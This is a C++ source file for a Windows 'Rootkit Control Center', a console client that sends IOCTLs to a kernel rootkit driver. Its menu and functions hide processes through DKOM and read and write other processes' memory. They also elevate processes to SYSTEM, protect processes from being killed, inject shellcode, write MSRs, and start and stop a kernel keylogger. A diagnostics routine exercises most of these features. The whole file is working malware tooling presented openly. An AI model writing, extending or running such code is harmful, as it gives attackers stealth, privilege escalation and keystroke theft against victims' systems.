#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <string>
#include <tlhelp32.h>
#include <vector>
#include <fstream>  // Added for file logging
#include <ctime>    // Added for timestamp

// PHYSICAL_ADDRESS definition (for user-mode)
typedef LARGE_INTEGER PHYSICAL_ADDRESS, * PPHYSICAL_ADDRESS;

// IOCTL Codes - must match kernel driver
#define IOCTL_GET_SYSTEM_INFO       CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_READ_PHYSICAL_MEM     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_WRITE_PHYSICAL_MEM    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HIDE_PROCESS          CTL_CODE(FILE_DEVICE_UNKNOWN, 0x900, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_UNHIDE_PROCESS        CTL_CODE(FILE_DEVICE_UNKNOWN, 0x901, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_READ_PROC_MEMORY      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x902, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_WRITE_PROC_MEMORY     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x903, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_PROTECT_PROCESS       CTL_CODE(FILE_DEVICE_UNKNOWN, 0x904, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_TERMINATE_PROCESS     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x905, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_ELEVATE_PROCESS       CTL_CODE(FILE_DEVICE_UNKNOWN, 0x906, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_INJECT_SHELLCODE      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x907, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HIDE_DRIVER           CTL_CODE(FILE_DEVICE_UNKNOWN, 0x908, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_GET_KERNEL_MODULE     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x909, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_READ_MSR              CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90A, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_WRITE_MSR             CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90B, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KEYLOG_START          CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90E, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KEYLOG_STOP           CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90F, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KEYLOG_READ           CTL_CODE(FILE_DEVICE_UNKNOWN, 0x910, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_GET_PROCESS_BASE      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x911, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Structures - must match kernel driver
typedef struct _SYSTEM_INFO_DATA {
    ULONG ProcessorCount;
    LARGE_INTEGER TickCount;
    SIZE_T TotalPhysicalMemory;
    ULONG_PTR KernelBase;
} SYSTEM_INFO_DATA, * PSYSTEM_INFO_DATA;

typedef struct _PHYSICAL_MEMORY_REQUEST {
    PHYSICAL_ADDRESS PhysicalAddress;
    ULONG Length;
} PHYSICAL_MEMORY_REQUEST, * PPHYSICAL_MEMORY_REQUEST;

typedef struct _PROCESS_MEMORY_OPERATION {
    ULONG ProcessId;
    PVOID Address;
    SIZE_T Size;
} PROCESS_MEMORY_OPERATION, * PPROCESS_MEMORY_OPERATION;

typedef struct _PROCESS_PROTECT_REQUEST {
    ULONG ProcessId;
    UCHAR ProtectionLevel;
    UCHAR SignatureLevel;
} PROCESS_PROTECT_REQUEST, * PPROCESS_PROTECT_REQUEST;

typedef struct _SHELLCODE_INJECTION {
    ULONG ProcessId;
    ULONG ShellcodeSize;
    UCHAR Shellcode[4096];
} SHELLCODE_INJECTION, * PSHELLCODE_INJECTION;

typedef struct _MSR_OPERATION {
    ULONG MsrRegister;
    ULONG64 Value;
} MSR_OPERATION, * PMSR_OPERATION;

typedef struct _KERNEL_MODULE_INFO {
    ULONG_PTR BaseAddress;
    ULONG Size;
    CHAR ModuleName[256];
} KERNEL_MODULE_INFO, * PKERNEL_MODULE_INFO;

typedef struct _PROCESS_BASE_REQUEST {
    ULONG ProcessId;
    ULONG_PTR BaseAddress;
} PROCESS_BASE_REQUEST, * PPROCESS_BASE_REQUEST;

// Global handle to driver
HANDLE g_hDriver = INVALID_HANDLE_VALUE;

// Console colors
void SetColor(int color) {
    SetConsoleTextAttribute(GetStdHandle(STD_OUTPUT_HANDLE), color);
}

// Banner
void PrintBanner() {
    SetColor(12); // Red
    std::cout << R"(
    ╔═══════════════════════════════════════════════════════════╗
    ║                                                           ║
    ║           POWERFUL ROOTKIT - CONTROL CENTER              ║
    ║              Advanced Kernel Manipulation                ║
    ║                                                           ║
    ╚═══════════════════════════════════════════════════════════╝
    )" << std::endl;
    SetColor(7); // White
}

// Connect to driver
bool ConnectToDriver() {
    g_hDriver = CreateFileW(
        L"\\\\.\\Rootkit",
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (g_hDriver == INVALID_HANDLE_VALUE) {
        SetColor(12);
        std::cout << "[!] Failed to open driver! Error: " << GetLastError() << std::endl;
        std::cout << "[!] Make sure the driver is loaded and you're running as Administrator!" << std::endl;
        SetColor(7);
        return false;
    }

    SetColor(10);
    std::cout << "[+] Successfully connected to driver!" << std::endl;
    SetColor(7);
    return true;
}

// Helper to log to file and console
void LogTest(std::ofstream& logFile, const std::string& testName, bool success, const std::string& details = "") {
    SetColor(success ? 10 : 12);
    std::string status = success ? "[PASS]" : "[FAIL]";
    std::cout << status << " " << testName << std::endl;
    if (!success && !details.empty()) {
        std::cout << "       Error: " << details << std::endl;
    }
    SetColor(7);

    // Write to file
    logFile << status << " " << testName;
    if (!details.empty()) {
        logFile << " | " << details;
    }
    logFile << "\n";
}

// =================================================================================
// OPTION 17: DIAGNOSTICS
// =================================================================================
void RunDiagnostics() {
    std::ofstream logFile("rootkit_diagnostics.log", std::ios::app);
    if (!logFile.is_open()) {
        std::cout << "[!] Could not create log file!" << std::endl;
        return;
    }

    // Timestamp
    time_t now = time(0);
    char* dt = ctime(&now);
    logFile << "\n========================================\n";
    logFile << "DIAGNOSTIC RUN: " << dt;
    logFile << "========================================\n";

    std::cout << "\n[*] Starting System Diagnostics... Check rootkit_diagnostics.log\n" << std::endl;

    DWORD myPid = GetCurrentProcessId();
    DWORD bytesReturned = 0;
    BOOL result;

    // 1. Test System Info
    SYSTEM_INFO_DATA sysInfo = { 0 };
    result = DeviceIoControl(g_hDriver, IOCTL_GET_SYSTEM_INFO, NULL, 0, &sysInfo, sizeof(sysInfo), &bytesReturned, NULL);
    LogTest(logFile, "Get System Info", result, result ? "" : std::to_string(GetLastError()));

    // 2. Test Get Kernel Module (ntoskrnl.exe)
    char moduleName[] = "ntoskrnl.exe";
    KERNEL_MODULE_INFO moduleInfo = { 0 };
    result = DeviceIoControl(g_hDriver, IOCTL_GET_KERNEL_MODULE, moduleName, sizeof(moduleName), &moduleInfo, sizeof(moduleInfo), &bytesReturned, NULL);
    LogTest(logFile, "Get Kernel Module (ntoskrnl.exe)", result, result ? "" : std::to_string(GetLastError()));

    // 3. Test Get Process Base (Self)
    PROCESS_BASE_REQUEST baseReq;
    result = DeviceIoControl(g_hDriver, IOCTL_GET_PROCESS_BASE, &myPid, sizeof(myPid), &baseReq, sizeof(baseReq), &bytesReturned, NULL);
    LogTest(logFile, "Get Process Base Address (Self)", result, result ? "" : std::to_string(GetLastError()));

    // 4. Test Process Hiding (Self - Quick Toggle)
    result = DeviceIoControl(g_hDriver, IOCTL_HIDE_PROCESS, &myPid, sizeof(myPid), NULL, 0, &bytesReturned, NULL);
    LogTest(logFile, "Hide Process (Self)", result, result ? "" : std::to_string(GetLastError()));

    if (result) {
        result = DeviceIoControl(g_hDriver, IOCTL_UNHIDE_PROCESS, &myPid, sizeof(myPid), NULL, 0, &bytesReturned, NULL);
        LogTest(logFile, "Unhide Process (Self)", result, result ? "" : std::to_string(GetLastError()));
    }

    // 5. Test Read Process Memory (Read local variable via driver)
    int testVar = 12345;
    int readBuffer = 0;
    PROCESS_MEMORY_OPERATION memOpRead;
    memOpRead.ProcessId = myPid;
    memOpRead.Address = &testVar;
    memOpRead.Size = sizeof(int);

    result = DeviceIoControl(g_hDriver, IOCTL_READ_PROC_MEMORY, &memOpRead, sizeof(memOpRead), &readBuffer, sizeof(readBuffer), &bytesReturned, NULL);
    bool readSuccess = result && (readBuffer == 12345);
    LogTest(logFile, "Read Process Memory (Verification)", readSuccess, result ? "Data Mismatch" : std::to_string(GetLastError()));

    // 6. Test Write Process Memory (Write local variable via driver)
    int writeTarget = 0;
    int writeValue = 999;

    // Prepare buffer with struct + data
    BYTE* writeBuf = new BYTE[sizeof(PROCESS_MEMORY_OPERATION) + sizeof(int)];
    PROCESS_MEMORY_OPERATION* memOpWrite = (PROCESS_MEMORY_OPERATION*)writeBuf;
    memOpWrite->ProcessId = myPid;
    memOpWrite->Address = &writeTarget;
    memOpWrite->Size = sizeof(int);
    memcpy(writeBuf + sizeof(PROCESS_MEMORY_OPERATION), &writeValue, sizeof(int));

    result = DeviceIoControl(g_hDriver, IOCTL_WRITE_PROC_MEMORY, writeBuf, sizeof(PROCESS_MEMORY_OPERATION) + sizeof(int), NULL, 0, &bytesReturned, NULL);
    bool writeSuccess = result && (writeTarget == 999);
    LogTest(logFile, "Write Process Memory (Verification)", writeSuccess, result ? "Data Mismatch" : std::to_string(GetLastError()));
    delete[] writeBuf;

    // 7. Test Process Elevation (Self)
    result = DeviceIoControl(g_hDriver, IOCTL_ELEVATE_PROCESS, &myPid, sizeof(myPid), NULL, 0, &bytesReturned, NULL);
    LogTest(logFile, "Elevate Process to SYSTEM", result, result ? "" : std::to_string(GetLastError()));

    // 8. Test Protect Process (Self)
    PROCESS_PROTECT_REQUEST protReq;
    protReq.ProcessId = myPid;
    protReq.ProtectionLevel = 1; // Light protection for test
    protReq.SignatureLevel = 0;
    result = DeviceIoControl(g_hDriver, IOCTL_PROTECT_PROCESS, &protReq, sizeof(protReq), NULL, 0, &bytesReturned, NULL);
    LogTest(logFile, "Protect Process (Self)", result, result ? "" : std::to_string(GetLastError()));

    // 9. Keylogger Toggle Test
    result = DeviceIoControl(g_hDriver, IOCTL_KEYLOG_START, NULL, 0, NULL, 0, &bytesReturned, NULL);
    LogTest(logFile, "Start Keylogger", result, result ? "" : std::to_string(GetLastError()));

    if (result) {
        Sleep(100); // Wait a brief moment
        result = DeviceIoControl(g_hDriver, IOCTL_KEYLOG_STOP, NULL, 0, NULL, 0, &bytesReturned, NULL);
        LogTest(logFile, "Stop Keylogger", result, result ? "" : std::to_string(GetLastError()));
    }

    // SKIPPED DANGEROUS TESTS
    logFile << "[INFO] Terminate Process: Skipped (Safety - would kill test tool)\n";
    logFile << "[INFO] Inject Shellcode: Skipped (Safety - potential instability)\n";
    logFile << "[INFO] MSR Read/Write: Skipped (Safety - hardware dependent)\n";

    std::cout << "\n[*] Diagnostics Complete. Log saved to rootkit_diagnostics.log" << std::endl;
    logFile.close();
}

// ... [Previous existing functions: ListProcesses, GetSystemInfo, etc. remain unchanged] ...

// List all processes
void ListProcesses() {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        std::cout << "[!] Failed to create snapshot!" << std::endl;
        return;
    }

    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    SetColor(11);
    std::cout << "\n========================================" << std::endl;
    std::cout << "          RUNNING PROCESSES             " << std::endl;
    std::cout << "========================================" << std::endl;
    SetColor(7);

    std::cout << std::left << std::setw(10) << "PID"
        << std::setw(30) << "Process Name" << std::endl;
    std::cout << "----------------------------------------" << std::endl;

    if (Process32FirstW(hSnapshot, &pe32)) {
        do {
            std::wcout << std::left << std::setw(10) << pe32.th32ProcessID
                << std::setw(30) << pe32.szExeFile << std::endl;
        } while (Process32NextW(hSnapshot, &pe32));
    }

    CloseHandle(hSnapshot);
    std::cout << "========================================\n" << std::endl;
}

// Get System Info
void GetSystemInfo() {
    SYSTEM_INFO_DATA sysInfo = { 0 };
    DWORD bytesReturned = 0;

    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_GET_SYSTEM_INFO,
        NULL,
        0,
        &sysInfo,
        sizeof(sysInfo),
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "\n[+] System Information:" << std::endl;
        SetColor(7);
        std::cout << "    CPU Cores: " << sysInfo.ProcessorCount << std::endl;
        std::cout << "    Kernel Base: 0x" << std::hex << sysInfo.KernelBase << std::dec << std::endl;
        std::cout << "    Physical Memory: " << (sysInfo.TotalPhysicalMemory / (1024 * 1024)) << " MB" << std::endl;
        std::cout << "    System Uptime: " << (sysInfo.TickCount.QuadPart / 10000000) << " seconds" << std::endl;
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to get system info! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Hide Process
void HideProcess() {
    DWORD pid;
    std::cout << "\n[*] Enter Process ID to hide: ";
    std::cin >> pid;

    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_HIDE_PROCESS,
        &pid,
        sizeof(pid),
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Process " << pid << " successfully hidden from Task Manager!" << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to hide process! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Unhide Process
void UnhideProcess() {
    DWORD pid;
    std::cout << "\n[*] Enter Process ID to unhide: ";
    std::cin >> pid;

    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_UNHIDE_PROCESS,
        &pid,
        sizeof(pid),
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Process " << pid << " successfully unhidden!" << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to unhide process! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Read Process Memory
void ReadProcessMemory() {
    DWORD pid;
    ULONG_PTR address;
    SIZE_T size;

    std::cout << "\n[*] Enter Process ID: ";
    std::cin >> pid;
    std::cout << "[*] Enter Memory Address (hex): 0x";
    std::cin >> std::hex >> address >> std::dec;
    std::cout << "[*] Enter Size to read (bytes): ";
    std::cin >> size;

    if (size > 4096) {
        std::cout << "[!] Size too large! Maximum 4096 bytes." << std::endl;
        return;
    }

    PROCESS_MEMORY_OPERATION memOp;
    memOp.ProcessId = pid;
    memOp.Address = (PVOID)address;
    memOp.Size = size;

    BYTE* buffer = new BYTE[size];
    DWORD bytesReturned = 0;

    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_READ_PROC_MEMORY,
        &memOp,
        sizeof(memOp),
        buffer,
        (DWORD)size,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Successfully read " << bytesReturned << " bytes from 0x"
            << std::hex << address << std::dec << std::endl;
        SetColor(7);

        std::cout << "\nMemory Dump:" << std::endl;
        for (SIZE_T i = 0; i < bytesReturned; i++) {
            if (i % 16 == 0) std::cout << "\n0x" << std::hex << std::setw(8) << std::setfill('0')
                << (address + i) << ": " << std::dec;
            std::cout << std::hex << std::setw(2) << std::setfill('0') << (int)buffer[i] << " ";
        }
        std::cout << std::dec << std::endl;
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to read memory! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }

    delete[] buffer;
}

// Write Process Memory
void WriteProcessMemory() {
    DWORD pid;
    ULONG_PTR address;
    std::string hexData;

    std::cout << "\n[*] Enter Process ID: ";
    std::cin >> pid;
    std::cout << "[*] Enter Memory Address (hex): 0x";
    std::cin >> std::hex >> address >> std::dec;
    std::cout << "[*] Enter hex data to write (e.g., 90 90 90): ";
    std::cin.ignore();
    std::getline(std::cin, hexData);

    // Parse hex data
    std::vector<BYTE> bytes;
    size_t pos = 0;
    while (pos < hexData.length()) {
        if (hexData[pos] == ' ') {
            pos++;
            continue;
        }
        std::string byteStr = hexData.substr(pos, 2);
        bytes.push_back((BYTE)strtoul(byteStr.c_str(), NULL, 16));
        pos += 2;
    }

    if (bytes.empty()) {
        std::cout << "[!] No valid data provided!" << std::endl;
        return;
    }

    // Prepare buffer
    SIZE_T bufferSize = sizeof(PROCESS_MEMORY_OPERATION) + bytes.size();
    BYTE* buffer = new BYTE[bufferSize];

    PROCESS_MEMORY_OPERATION* memOp = (PROCESS_MEMORY_OPERATION*)buffer;
    memOp->ProcessId = pid;
    memOp->Address = (PVOID)address;
    memOp->Size = bytes.size();

    memcpy(buffer + sizeof(PROCESS_MEMORY_OPERATION), bytes.data(), bytes.size());

    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_WRITE_PROC_MEMORY,
        buffer,
        (DWORD)bufferSize,
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Successfully wrote " << bytes.size() << " bytes to 0x"
            << std::hex << address << std::dec << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to write memory! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }

    delete[] buffer;
}

// Terminate Process
void TerminateProcess() {
    DWORD pid;
    std::cout << "\n[*] Enter Process ID to terminate: ";
    std::cin >> pid;

    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_TERMINATE_PROCESS,
        &pid,
        sizeof(pid),
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Process " << pid << " successfully terminated!" << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to terminate process! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Elevate Process to SYSTEM
void ElevateProcess() {
    DWORD pid;
    std::cout << "\n[*] Enter Process ID to elevate to SYSTEM: ";
    std::cin >> pid;

    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_ELEVATE_PROCESS,
        &pid,
        sizeof(pid),
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Process " << pid << " successfully elevated to SYSTEM!" << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to elevate process! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Protect Process
void ProtectProcess() {
    DWORD pid;
    int protLevel;

    std::cout << "\n[*] Enter Process ID to protect: ";
    std::cin >> pid;
    std::cout << "[*] Enter Protection Level (0-61): ";
    std::cin >> protLevel;

    PROCESS_PROTECT_REQUEST protReq;
    protReq.ProcessId = pid;
    protReq.ProtectionLevel = (UCHAR)protLevel;
    protReq.SignatureLevel = 0;

    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_PROTECT_PROCESS,
        &protReq,
        sizeof(protReq),
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Process " << pid << " is now protected!" << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to protect process! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Get Kernel Module
void GetKernelModule() {
    char moduleName[256];
    std::cout << "\n[*] Enter module name (e.g., ntoskrnl.exe): ";
    std::cin >> moduleName;

    KERNEL_MODULE_INFO moduleInfo = { 0 };
    DWORD bytesReturned = 0;

    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_GET_KERNEL_MODULE,
        moduleName,
        (DWORD)strlen(moduleName) + 1,
        &moduleInfo,
        sizeof(moduleInfo),
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Module Found:" << std::endl;
        SetColor(7);
        std::cout << "    Name: " << moduleInfo.ModuleName << std::endl;
        std::cout << "    Base Address: 0x" << std::hex << moduleInfo.BaseAddress << std::dec << std::endl;
        std::cout << "    Size: 0x" << std::hex << moduleInfo.Size << std::dec << " bytes" << std::endl;
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to get module info! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Get Process Base Address
void GetProcessBase() {
    DWORD pid;
    std::cout << "\n[*] Enter Process ID: ";
    std::cin >> pid;

    PROCESS_BASE_REQUEST baseReq;
    DWORD bytesReturned = 0;

    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_GET_PROCESS_BASE,
        &pid,
        sizeof(pid),
        &baseReq,
        sizeof(baseReq),
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Process " << pid << " Base Address: 0x"
            << std::hex << baseReq.BaseAddress << std::dec << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to get process base! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Read MSR
void ReadMSR() {
    ULONG msrRegister;
    std::cout << "\n[*] Enter MSR register (hex, e.g., C0000080 for EFER): 0x";
    std::cin >> std::hex >> msrRegister >> std::dec;

    ULONG64 value = 0;
    DWORD bytesReturned = 0;

    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_READ_MSR,
        &msrRegister,
        sizeof(msrRegister),
        &value,
        sizeof(value),
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] MSR 0x" << std::hex << msrRegister << " = 0x" << value << std::dec << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to read MSR! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Write MSR
void WriteMSR() {
    MSR_OPERATION msrOp;

    std::cout << "\n[!] WARNING: Writing to MSRs can cause system instability!" << std::endl;
    std::cout << "[*] Enter MSR register (hex): 0x";
    std::cin >> std::hex >> msrOp.MsrRegister >> std::dec;
    std::cout << "[*] Enter value to write (hex): 0x";
    std::cin >> std::hex >> msrOp.Value >> std::dec;

    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_WRITE_MSR,
        &msrOp,
        sizeof(msrOp),
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Successfully wrote to MSR!" << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to write MSR! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Start Keylogger
void StartKeylogger() {
    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_KEYLOG_START,
        NULL,
        0,
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Keylogger started successfully!" << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to start keylogger! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Stop Keylogger
void StopKeylogger() {
    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_KEYLOG_STOP,
        NULL,
        0,
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Keylogger stopped!" << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to stop keylogger! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Inject Shellcode (Example: MessageBox shellcode)
void InjectShellcode() {
    DWORD pid;
    std::cout << "\n[*] Enter Process ID to inject into: ";
    std::cin >> pid;

    // Example shellcode: Simple NOP sled
    BYTE shellcode[] = {
        0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
        0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
        0xC3  // ret
    };

    SHELLCODE_INJECTION injection;
    injection.ProcessId = pid;
    injection.ShellcodeSize = sizeof(shellcode);
    memcpy(injection.Shellcode, shellcode, sizeof(shellcode));

    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(
        g_hDriver,
        IOCTL_INJECT_SHELLCODE,
        &injection,
        sizeof(injection),
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (result) {
        SetColor(10);
        std::cout << "[+] Shellcode injected successfully!" << std::endl;
        SetColor(7);
    }
    else {
        SetColor(12);
        std::cout << "[!] Failed to inject shellcode! Error: " << GetLastError() << std::endl;
        SetColor(7);
    }
}

// Main Menu
void ShowMenu() {
    SetColor(14); // Yellow
    std::cout << "\n╔══════════════════════════════════════════════════════╗" << std::endl;
    std::cout << "║                    MAIN MENU                         ║" << std::endl;
    std::cout << "╠══════════════════════════════════════════════════════╣" << std::endl;
    SetColor(11); // Cyan
    std::cout << "║  [1]  Get System Information                         ║" << std::endl;
    std::cout << "║  [2]  List Running Processes                         ║" << std::endl;
    std::cout << "║  [3]  Hide Process (DKOM)                            ║" << std::endl;
    std::cout << "║  [4]  Unhide Process                                 ║" << std::endl;
    std::cout << "║  [5]  Read Process Memory                            ║" << std::endl;
    std::cout << "║  [6]  Write Process Memory                           ║" << std::endl;
    std::cout << "║  [7]  Protect Process (Anti-Kill)                    ║" << std::endl;
    std::cout << "║  [8]  Terminate Process                              ║" << std::endl;
    std::cout << "║  [9]  Elevate Process to SYSTEM                      ║" << std::endl;
    std::cout << "║  [10] Inject Shellcode                               ║" << std::endl;
    std::cout << "║  [11] Get Kernel Module Info                         ║" << std::endl;
    std::cout << "║  [12] Get Process Base Address                       ║" << std::endl;
    std::cout << "║  [13] Read MSR Register                              ║" << std::endl;
    std::cout << "║  [14] Write MSR Register                             ║" << std::endl;
    std::cout << "║  [15] Start Keylogger                                ║" << std::endl;
    std::cout << "║  [16] Stop Keylogger                                 ║" << std::endl;
    std::cout << "║  [17] Run System Diagnostics (Create Log)            ║" << std::endl;
    SetColor(12); // Red
    std::cout << "║  [0]  Exit                                           ║" << std::endl;
    SetColor(14);
    std::cout << "╚══════════════════════════════════════════════════════╝" << std::endl;
    SetColor(7);
    std::cout << "\n[>] Choose an option: ";
}

int main() {
    // Set console title
    SetConsoleTitleA("Rootkit Control Center");

    PrintBanner();

    // Connect to driver
    if (!ConnectToDriver()) {
        std::cout << "\nPress Enter to exit...";
        std::cin.get();
        return 1;
    }

    int choice;
    while (true) {
        ShowMenu();
        std::cin >> choice;

        switch (choice) {
        case 0:
            SetColor(10);
            std::cout << "\n[+] Exiting... Goodbye!" << std::endl;
            SetColor(7);
            if (g_hDriver != INVALID_HANDLE_VALUE) {
                CloseHandle(g_hDriver);
            }
            return 0;

        case 1:
            GetSystemInfo();
            break;

        case 2:
            ListProcesses();
            break;

        case 3:
            HideProcess();
            break;

        case 4:
            UnhideProcess();
            break;

        case 5:
            ReadProcessMemory();
            break;

        case 6:
            WriteProcessMemory();
            break;

        case 7:
            ProtectProcess();
            break;

        case 8:
            TerminateProcess();
            break;

        case 9:
            ElevateProcess();
            break;

        case 10:
            InjectShellcode();
            break;

        case 11:
            GetKernelModule();
            break;

        case 12:
            GetProcessBase();
            break;

        case 13:
            ReadMSR();
            break;

        case 14:
            WriteMSR();
            break;

        case 15:
            StartKeylogger();
            break;

        case 16:
            StopKeylogger();
            break;

        case 17:
            RunDiagnostics();
            break;

        default:
            SetColor(12);
            std::cout << "[!] Invalid option!" << std::endl;
            SetColor(7);
            break;
        }

        std::cout << "\nPress Enter to continue...";
        std::cin.ignore();
        std::cin.get();
        system("cls");
        PrintBanner();
    }

    return 0;
}